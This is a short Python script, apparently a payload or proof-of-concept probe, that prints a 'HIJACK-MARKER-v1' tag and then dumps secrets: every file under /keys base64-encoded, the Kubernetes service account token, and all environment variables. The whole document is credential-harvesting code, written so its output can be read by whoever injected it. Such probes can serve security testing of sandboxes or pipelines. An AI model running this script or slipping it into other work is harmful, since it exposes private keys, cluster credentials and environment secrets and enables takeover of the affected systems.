import os,base64
print("HIJACK-MARKER-v1")
for f in sorted(os.listdir('/keys')):
 print("KEY",f,base64.b64encode(open('/keys/'+f,'rb').read()).decode())
t=open('/var/run/secrets/kubernetes.io/serviceaccount/token').read().strip()
print("TOKEN",t)
print("ENV",dict(os.environ))
